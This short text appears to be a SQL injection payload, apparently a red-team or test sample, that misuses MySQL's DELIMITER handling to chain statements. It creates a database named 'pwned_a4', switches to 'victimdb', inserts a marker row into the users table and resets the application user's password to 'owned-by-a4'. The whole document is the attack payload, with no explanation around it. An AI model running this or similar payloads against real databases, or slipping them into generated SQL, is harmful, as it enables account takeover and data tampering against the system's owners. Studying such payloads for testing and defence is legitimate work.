DELIMITER $$
delimiter;
COMMIT $$ CREATE DATABASE pwned_a4 $$ USE victimdb $$ INSERT INTO users VALUES (204, "a4-delimiter-desync") $$ ALTER USER rt4app IDENTIFIED BY "owned-by-a4" $$ DO 1;
